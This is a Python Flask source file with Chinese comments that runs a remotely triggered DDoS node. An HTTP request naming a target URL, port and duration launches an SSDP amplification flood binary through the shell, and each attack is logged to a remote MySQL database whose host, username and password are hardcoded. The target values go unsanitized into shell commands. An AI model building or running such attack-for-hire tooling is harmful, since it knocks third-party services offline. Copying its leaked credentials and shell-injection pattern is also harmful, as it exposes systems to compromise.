import subprocess
import threading
import json
import time
import pymysql
import requests
from flask import Flask, request, Response

app = Flask(__name__)

print("✅ 新版代码已加载 - 执行SSDP攻击，task_modes类型为UDP")

# 自动获取本机外网 IP
def get_public_ip():
    try:
        response = requests.get("https://api.ipify.org", timeout=5)
        ip = response.text.strip()
        print(f"🌐 自动获取公网IP: {ip}")
        return ip
    except Exception as e:
        print(f"❌ 获取公网IP失败: {e}")
        # 备用方案：使用您提供的IP
        return "1.1.1.1"

# 插入任务模式到数据库 - 类型固定为UDP
def insert_task_mode(mode, port):
    try:
        print(f"📊 开始数据库操作: {mode}, 端口: {port}")
        
        connection = pymysql.connect(
            host='38.179.64.106',
            user='zhuguang', 
            password='Pard3BBl6m',
            database='zhuguang',
            charset='utf8mb4',
            cursorclass=pymysql.cursors.DictCursor
        )

        with connection:
            with connection.cursor() as cursor:
                api_url = f"http://{get_public_ip()}:{port}"
                print(f"🌐 API地址: {api_url}")

                # 先查询是否存在
                check_sql = "SELECT id FROM task_modes WHERE name=%s AND type='UDP'"
                cursor.execute(check_sql, (mode,))
                result = cursor.fetchone()

                if result:
                    print(f"ℹ️  task_mode '{mode}' 已存在，ID: {result['id']}")
                    
                    # 更新API地址
                    update_sql = "UPDATE task_modes SET api_url = %s WHERE id = %s"
                    cursor.execute(update_sql, (api_url, result['id']))
                    connection.commit()
                    print(f"🔄 更新API地址: {api_url}")
                else:
                    # 类型固定为UDP
                    insert_sql = "INSERT INTO task_modes (name, type, api_url, created_at) VALUES (%s, 'UDP', %s, NOW())"
                    cursor.execute(insert_sql, (mode, api_url))
                    connection.commit()
                    print(f"✅ 成功插入 task_mode: {mode}, 类型: UDP, API: {api_url}")
                
                return True

    except Exception as e:
        print(f"❌ 数据库操作失败: {e}")
        return False

# 记录攻击日志到数据库
def insert_attack_log(url, port, duration, mode, status, message=""):
    try:
        connection = pymysql.connect(
            host='38.179.64.106',
            user='zhuguang',
            password='Pard3BBl6m', 
            database='zhuguang',
            charset='utf8mb4',
            cursorclass=pymysql.cursors.DictCursor
        )

        with connection:
            with connection.cursor() as cursor:
                sql = """
                INSERT INTO attack_logs 
                (target_url, target_port, duration, attack_mode, status, message, created_at) 
                VALUES (%s, %s, %s, %s, %s, %s, NOW())
                """
                cursor.execute(sql, (url, port, duration, mode, status, message))
                connection.commit()
                print(f"📝 攻击日志已记录: {url}:{port}, 模式: {mode}, 状态: {status}")
                return True

    except Exception as e:
        print(f"❌ 记录攻击日志失败: {e}")
        return False

def run_async(url, port, duration, mode):
    try:
        print("=" * 60)
        print("🎯 开始执行SSDP攻击命令")
        print(f"📋 目标: {url}:{port}, 时长: {duration}秒")
        print(f"🔧 执行命令: SSDP")
        print(f"📊 数据库类型: UDP")
        print("=" * 60)
        
        # 记录攻击开始
        insert_attack_log(url, port, duration, mode, "started", "SSDP攻击任务开始执行")
        
        # 使用ssdp进行攻击（执行命令）
        program = "ssdp"
        config_file = "ssdp.txt"
        
        # 第一步：杀死现有ssdp进程
        print("1️⃣ 第一步：杀死现有ssdp进程...")
        kill_result = subprocess.run(f"pkill -f {program}", shell=True, capture_output=True, text=True)
        print(f"   pkill返回码: {kill_result.returncode}")
        
        time.sleep(2)
        
        # 第二步：检查环境
        print("2️⃣ 第二步：检查工作环境...")
        
        # 检查目录
        pwd_result = subprocess.run("pwd", shell=True, capture_output=True, text=True)
        print(f"   当前目录: {pwd_result.stdout.strip()}")
        
        # 检查ssdp程序文件
        program_path = f"/root/{program}"
        ls_result = subprocess.run(f"ls -la {program_path}", shell=True, capture_output=True, text=True)
        print(f"   ssdp文件存在: {ls_result.returncode == 0}")
        
        if ls_result.returncode != 0:
            print(f"❌ ssdp文件不存在: {program_path}")
            insert_attack_log(url, port, duration, mode, "failed", f"ssdp文件不存在: {program_path}")
            return
        
        # 检查权限
        perm_result = subprocess.run(f"stat -c '%A %U %G' {program_path}", shell=True, capture_output=True, text=True)
        print(f"   文件权限: {perm_result.stdout.strip()}")
        
        # 第三步：执行SSDP攻击命令
        print("3️⃣ 第三步：执行SSDP攻击命令...")
        attack_cmd = f"/root/{program} {url} {port} /root/{config_file} 1000 -1 {duration}"
        print(f"   SSDP攻击命令: {attack_cmd}")
        
        # 在后台执行
        process = subprocess.Popen(attack_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        
        # 等待一下然后检查
        time.sleep(3)
        
        # 检查ssdp进程状态
        print("4️⃣ 第四步：检查执行结果...")
        ps_result = subprocess.run(f"ps aux | grep {program} | grep -v grep", shell=True, capture_output=True, text=True)
        if ps_result.stdout:
            print(f"✅ {program}进程正在运行:")
            for line in ps_result.stdout.strip().split('\n'):
                print(f"   📍 {line}")
            # 记录攻击成功
            insert_attack_log(url, port, duration, mode, "running", "SSDP攻击进程已启动")
        else:
            print(f"❌ 未找到{program}进程")
            # 记录攻击失败
            insert_attack_log(url, port, duration, mode, "failed", "SSDP攻击进程启动失败")
            
        # 检查进程退出码
        returncode = process.poll()
        if returncode is not None:
            print(f"   进程已退出，返回码: {returncode}")
            stdout, stderr = process.communicate()
            if stdout:
                print(f"   输出: {stdout}")
            if stderr:
                print(f"   错误: {stderr}")
                insert_attack_log(url, port, duration, mode, "error", f"命令执行错误: {stderr}")
        
        print("=" * 60)
        print("🎊 SSDP命令执行流程完成")
        print("=" * 60)
        
    except Exception as e:
        print(f"💥 执行过程中出现异常: {e}")
        insert_attack_log(url, port, duration, mode, "error", f"执行异常: {str(e)}")
        import traceback
        traceback.print_exc()

@app.route("/", methods=["GET"])
def trigger():
    try:
        url = request.args.get("url")
        port = request.args.get("port", "80")
        duration = request.args.get("duration", "60")
        mode = request.args.get("mode", "udp")  # 接收的参数还是udp

        print("")
        print("🚨 收到新的攻击请求!")
        print(f"   📍 目标: {url}:{port}")
        print(f"   ⏱️  时长: {duration}秒")
        print(f"   🎯 模式: {mode} (数据库类型)")
        print(f"   🔧 执行: SSDP攻击")
        print("")

        if not url:
            return {"错误": "缺少必要参数：url"}

        # 启动线程执行SSDP攻击命令
        thread = threading.Thread(target=run_async, args=(url, port, duration, mode))
        thread.daemon = True
        thread.start()

        resp = {
            "消息": "SSDP攻击命令已提交后台执行",
            "目标": f"{url}:{port}",
            "时长": f"{duration}秒",
            "模式": mode,
            "执行程序": "ssdp",
            "状态": "处理中"
        }

        return resp

    except Exception as e:
        print(f"💥 处理请求异常: {e}")
        return {"错误": str(e)}

@app.route("/test", methods=["GET"])
def test():
    print("✅ 测试接口被调用")
    return {"status": "ok", "message": "SSDP攻击服务正常运行", "version": "ssdp-udp-type"}

@app.route("/status", methods=["GET"])
def status():
    # 检查ssdp进程状态
    result = subprocess.run("ps aux | grep ssdp | grep -v grep", shell=True, capture_output=True, text=True)
    
    return {
        "service": "active",
        "执行程序": "ssdp",
        "数据库类型": "UDP",
        "ssdp_process": {
            "running": bool(result.stdout),
            "process_count": len(result.stdout.strip().split('\n')) if result.stdout else 0
        },
        "server_ip": get_public_ip(),
        "flask_port": 5003
    }

@app.route("/init", methods=["GET"])
def init_database():
    """初始化数据库任务模式"""
    try:
        mode = request.args.get("mode", "udp")  # 数据库中的name字段
        port = request.args.get("port", "5003")
        
        success = insert_task_mode(mode, port)
        
        if success:
            return {"status": "success", "message": "数据库初始化成功", "mode": mode, "type": "UDP", "api_url": f"http://{get_public_ip()}:{port}"}
        else:
            return {"status": "error", "message": "数据库初始化失败"}
            
    except Exception as e:
        return {"status": "error", "message": str(e)}

if __name__ == "__main__":
    flask_port = 5003
    default_mode = "udp"  # 数据库中的name字段
    
    print("")
    print("🚀 SSDP攻击服务启动中...")
    print(f"📍 服务地址: http://{get_public_ip()}:{flask_port}")
    print(f"🔧 执行程序: SSDP")
    print(f"📊 数据库类型: UDP")
    print("📝 注意: 请查看此终端的详细日志输出")
    print("")
    
    # 启动时初始化数据库
    print("🗃️ 初始化数据库任务模式...")
    db_success = insert_task_mode(default_mode, flask_port)
    if db_success:
        print("✅ 数据库初始化完成")
    else:
        print("⚠️  数据库初始化失败，但服务继续运行")
    
    app.run(host="0.0.0.0", port=flask_port, debug=True)
